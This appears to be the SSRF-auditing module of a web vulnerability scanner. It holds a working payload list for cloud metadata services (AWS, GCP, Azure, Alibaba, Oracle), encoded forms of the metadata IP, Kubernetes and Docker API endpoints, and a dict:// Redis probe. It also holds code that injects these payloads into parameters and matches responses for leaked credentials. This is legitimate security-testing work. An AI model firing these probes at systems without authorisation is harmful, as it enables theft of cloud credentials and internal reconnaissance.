"""
NetSpecter Enterprise Server-Side Request Forgery (SSRF) Active Auditor.
Performs active multi-vector SSRF probing against query and form parameters.
Tests Cloud Metadata endpoints (AWS IMDSv1/v2, GCP, Azure, Alibaba), IP obfuscations
(Dword, Hex, Octal, IPv6-mapped, DNS rebinding), loopback interfaces, and internal protocols.
"""

from __future__ import annotations

import logging
import re
from typing import NamedTuple
from urllib.parse import ParseResult, parse_qs, urlencode, urlparse, urlunparse

import httpx

from netspecter.core.models import RiskSeverity, WebFinding

logger = logging.getLogger("netspecter.web.ssrf_audit")


class SsrfProbe(NamedTuple):
    probe_url: str
    category: str
    expected_pattern: re.Pattern | None
    headers: dict[str, str] | None = None


# Known parameters frequently handling URL fetching, webhooks, or proxies
SSRF_CANDIDATE_PARAMETERS = frozenset(
    {
        "url",
        "uri",
        "target",
        "dest",
        "destination",
        "redirect",
        "redirect_url",
        "next",
        "feed",
        "webhook",
        "callback",
        "fetch",
        "proxy",
        "host",
        "domain",
        "site",
        "link",
        "api_url",
        "endpoint",
        "source",
        "data_url",
        "avatar_url",
        "image_url",
        "file_url",
    }
)

# Enterprise SSRF Probes: Cloud Metadata, Obfuscations, and Internal Loopback
SSRF_ACTIVE_PROBES: list[SsrfProbe] = [
    # 1. AWS IMDSv1 Metadata
    SsrfProbe(
        probe_url="http://169.254.169.254/latest/meta-data/",
        category="Cloud Metadata (AWS IMDSv1)",
        expected_pattern=re.compile(
            r"\b(ami-id|instance-id|iam/security-credentials|local-ipv4|public-keys)\b",
            re.IGNORECASE,
        ),
    ),
    # 2. GCP Metadata (requires Metadata-Flavor header)
    SsrfProbe(
        probe_url="http://metadata.google.internal/computeMetadata/v1/instance/id",
        category="Cloud Metadata (Google Cloud Platform)",
        expected_pattern=re.compile(r"^\d{10,25}$"),
        headers={"Metadata-Flavor": "Google"},
    ),
    # 3. Azure Instance Metadata
    SsrfProbe(
        probe_url="http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        category="Cloud Metadata (Microsoft Azure)",
        expected_pattern=re.compile(r'"compute":\s*\{|"vmId":', re.IGNORECASE),
        headers={"Metadata": "true"},
    ),
    # 4. DigitalOcean Metadata
    SsrfProbe(
        probe_url="http://169.254.169.254/metadata/v1/id",
        category="Cloud Metadata (DigitalOcean)",
        expected_pattern=re.compile(r"^\d{6,12}$"),
    ),
    # 5. Dword IP Obfuscation for AWS Metadata (2852039166 = 169.254.169.254)
    SsrfProbe(
        probe_url="http://2852039166/latest/meta-data/",
        category="Cloud Metadata (Dword IP Obfuscation)",
        expected_pattern=re.compile(r"\b(ami-id|instance-id|iam)\b", re.IGNORECASE),
    ),
    # 6. Hex IP Obfuscation for AWS Metadata (0xa9fea9fe = 169.254.169.254)
    SsrfProbe(
        probe_url="http://0xa9fea9fe/latest/meta-data/",
        category="Cloud Metadata (Hex IP Obfuscation)",
        expected_pattern=re.compile(r"\b(ami-id|instance-id|iam)\b", re.IGNORECASE),
    ),
    # 7. Octal IP Obfuscation (0251.0372.0251.0372)
    SsrfProbe(
        probe_url="http://0251.0372.0251.0372/latest/meta-data/",
        category="Cloud Metadata (Octal IP Obfuscation)",
        expected_pattern=re.compile(r"\b(ami-id|instance-id|iam)\b", re.IGNORECASE),
    ),
    # 8. IPv6-mapped IPv4 Address
    SsrfProbe(
        probe_url="http://[::ffff:169.254.169.254]/latest/meta-data/",
        category="Cloud Metadata (IPv6-Mapped IPv4)",
        expected_pattern=re.compile(r"\b(ami-id|instance-id|iam)\b", re.IGNORECASE),
    ),
    # 9. Public DNS Rebinding Domain (nip.io resolves to 169.254.169.254)
    SsrfProbe(
        probe_url="http://169.254.169.254.nip.io/latest/meta-data/",
        category="Cloud Metadata (DNS Rebinding Bypass)",
        expected_pattern=re.compile(r"\b(ami-id|instance-id|iam)\b", re.IGNORECASE),
    ),
    # 10. Alibaba Cloud ECS Metadata (100.100.100.200)
    SsrfProbe(
        probe_url="http://100.100.100.200/latest/meta-data/",
        category="Cloud Metadata (Alibaba Cloud ECS)",
        expected_pattern=re.compile(
            r"\b(instance-id|image-id|ram/security-credentials)\b", re.IGNORECASE
        ),
    ),
    # 11. Oracle Cloud Infrastructure (OCI) Metadata
    SsrfProbe(
        probe_url="http://169.254.169.254/opc/v1/instance/",
        category="Cloud Metadata (Oracle Cloud Infrastructure)",
        expected_pattern=re.compile(r'"availabilityDomain":|"compartmentId":', re.IGNORECASE),
        headers={"Authorization": "Bearer Oracle"},
    ),
    # 12. Kubernetes Cluster Internal Service DNS
    SsrfProbe(
        probe_url="https://kubernetes.default.svc/api/v1",
        category="Internal Infrastructure (Kubernetes API)",
        expected_pattern=re.compile(r'"kind":\s*"APIResourceList"|"paths":\s*\[', re.IGNORECASE),
    ),
    # 13. Docker Engine Daemon API
    SsrfProbe(
        probe_url="http://127.0.0.1:2375/version",
        category="Internal Infrastructure (Docker Engine API)",
        expected_pattern=re.compile(r'"ApiVersion":|"DockerVersion":', re.IGNORECASE),
    ),
    # 14. Octal Localhost Loopback Representation (0177.0.0.1 = 127.0.0.1)
    SsrfProbe(
        probe_url="http://0177.0.0.1:80/",
        category="Internal Network (Octal Localhost Loopback)",
        expected_pattern=None,
    ),
    # 15. CIDR Loopback Subnet (127.127.127.127)
    SsrfProbe(
        probe_url="http://127.127.127.127:80/",
        category="Internal Network (Class A Loopback Subnet)",
        expected_pattern=None,
    ),
    # 16. Protocol Smuggling & Internal Cache (Gopher / Dict)
    SsrfProbe(
        probe_url="dict://127.0.0.1:6379/info",
        category="Protocol Smuggling (Dict Redis Probe)",
        expected_pattern=re.compile(r"redis_version:|redis_mode:", re.IGNORECASE),
    ),
    # 17. Localhost Loopback Interface Probing
    SsrfProbe(
        probe_url="http://127.0.0.1:80/",
        category="Internal Network (Localhost Loopback)",
        expected_pattern=None,
    ),
    SsrfProbe(
        probe_url="http://localhost:80/",
        category="Internal Network (Localhost Alias)",
        expected_pattern=None,
    ),
    SsrfProbe(
        probe_url="http://[::1]:80/",
        category="Internal Network (IPv6 Localhost)",
        expected_pattern=None,
    ),
]

# Patterns indicating internal connection attempts or network errors resulting from SSRF
SSRF_NETWORK_ERROR_PATTERNS = [
    re.compile(r"Connection refused", re.IGNORECASE),
    re.compile(
        r"Failed to connect to (169\.254\.169\.254|127\.0\.0\.1|localhost|metadata)", re.IGNORECASE
    ),
    re.compile(r"Network is unreachable", re.IGNORECASE),
    re.compile(r"No route to host", re.IGNORECASE),
    re.compile(r"cURL error \d+: Failed to connect", re.IGNORECASE),
    re.compile(r"requests\.exceptions\.ConnectionError", re.IGNORECASE),
]


async def audit_ssrf(
    client: httpx.AsyncClient,
    target_url: str,
    params: dict[str, str] | None = None,
    audit_all_params: bool = False,
) -> list[WebFinding]:
    """
    Executes active, non-destructive SSRF verification against candidate parameters.

    Tests cloud metadata exposure, IP encoding bypasses, and internal loopback reachability.
    Returns list of verified WebFinding objects with OWASP ASVS compliance mapping.
    """
    findings: list[WebFinding] = []
    parsed_base = urlparse(target_url)

    # 1. Determine target parameters to probe
    test_params: dict[str, str] = {}
    if params:
        test_params = dict(params)
    elif parsed_base.query:
        query_dict = parse_qs(parsed_base.query, keep_blank_values=True)
        test_params = {k: v[0] if v else "" for k, v in query_dict.items()}

    if not test_params:
        return findings

    # Filter candidate parameters unless audit_all_params is True
    target_candidates: dict[str, str] = {}
    for param_name, orig_val in test_params.items():
        if audit_all_params or param_name.lower() in SSRF_CANDIDATE_PARAMETERS:
            target_candidates[param_name] = orig_val
        elif orig_val.startswith(("http://", "https://", "ftp://")):
            target_candidates[param_name] = orig_val

    if not target_candidates:
        return findings

    # 2. Iterate each candidate parameter and fire non-destructive probes
    for param_name in target_candidates:
        param_findings = await _probe_parameter_for_ssrf(
            client=client,
            target_url=target_url,
            parsed_base=parsed_base,
            all_params=test_params,
            target_param=param_name,
        )
        findings.extend(param_findings)
        if param_findings:
            # If critical cloud metadata finding is confirmed on this parameter, move to next
            break

    return findings


async def _probe_parameter_for_ssrf(
    client: httpx.AsyncClient,
    target_url: str,
    parsed_base: ParseResult,
    all_params: dict[str, str],
    target_param: str,
) -> list[WebFinding]:
    """Internal helper to probe a specific parameter across SSRF payload matrix."""
    findings: list[WebFinding] = []

    for probe in SSRF_ACTIVE_PROBES:
        fuzzed_query = dict(all_params)
        fuzzed_query[target_param] = probe.probe_url

        probe_url = urlunparse(
            (
                parsed_base.scheme,
                parsed_base.netloc,
                parsed_base.path,
                parsed_base.params,
                urlencode(fuzzed_query),
                parsed_base.fragment,
            )
        )

        try:
            req_headers = probe.headers or {}
            resp = await client.get(probe_url, headers=req_headers, follow_redirects=True)
            body_text = resp.text

            # Check 1: Confirmed Cloud Metadata Exposure (Critical)
            if probe.expected_pattern and probe.expected_pattern.search(body_text):
                matched_snippet = probe.expected_pattern.search(body_text).group(0)  # type: ignore
                findings.append(
                    WebFinding(
                        category="Server-Side Request Forgery (SSRF)",
                        title=f"Critical SSRF & Cloud Metadata Exposure in Parameter '{target_param}'",
                        severity=RiskSeverity.CRITICAL,
                        endpoint=probe_url,
                        parameter=target_param,
                        description=(
                            f"Parameter '{target_param}' is vulnerable to active Server-Side Request Forgery (SSRF). "
                            f"The backend application fetched internal {probe.category} resource '{probe.probe_url}' "
                            f"and reflected sensitive cloud credentials/identity metadata directly in the response."
                        ),
                        evidence=(
                            f"Injected: {probe.probe_url} | HTTP Status: {resp.status_code} | "
                            f"Matched Metadata Pattern: '{matched_snippet}' ({probe.category})"
                        ),
                        remediation=(
                            "Enforce strict server-side destination validation using an approved URL allowlist. "
                            "Block requests to link-local cloud metadata addresses (169.254.169.254, [fd00:ec2::254], "
                            "metadata.google.internal) and RFC 1918 private subnets. Enforce AWS IMDSv2 (session tokens) "
                            "and GCP Metadata-Flavor header verification."
                        ),
                        owasp_tag="A10:2021-Server-Side Request Forgery",
                        cwe_id="CWE-918",
                    )
                )
                logger.warning(
                    "ssrf_metadata_confirmed target=%s param=%s vector=%s",
                    target_url,
                    target_param,
                    probe.category,
                )
                return findings  # Stop on definitive critical confirmation

            # Check 2: Network / Internal Connection Error Indicating Outbound SSRF Attempt
            for err_pat in SSRF_NETWORK_ERROR_PATTERNS:
                m_err = err_pat.search(body_text)
                if m_err:
                    findings.append(
                        WebFinding(
                            category="Server-Side Request Forgery (SSRF)",
                            title=f"Potential Blind SSRF Vector in Parameter '{target_param}'",
                            severity=RiskSeverity.HIGH,
                            endpoint=probe_url,
                            parameter=target_param,
                            description=(
                                f"Parameter '{target_param}' triggered an outbound server connection attempt to internal "
                                f"target '{probe.probe_url}'. The application leaked low-level network connection diagnostics: "
                                f"'{m_err.group(0)}'."
                            ),
                            evidence=f"Injected: {probe.probe_url} | Network Error Leak: '{m_err.group(0)}'",
                            remediation=(
                                "Prevent user-supplied input from dictating server network egress destinations. "
                                "Sanitize URLs, restrict target protocols to HTTP/HTTPS only, and block access to internal IP blocks."
                            ),
                            owasp_tag="A10:2021-Server-Side Request Forgery",
                            cwe_id="CWE-918",
                        )
                    )
                    return findings

        except Exception as e:
            logger.debug("SSRF probe error on %s: %s", probe_url, e)

    return findings
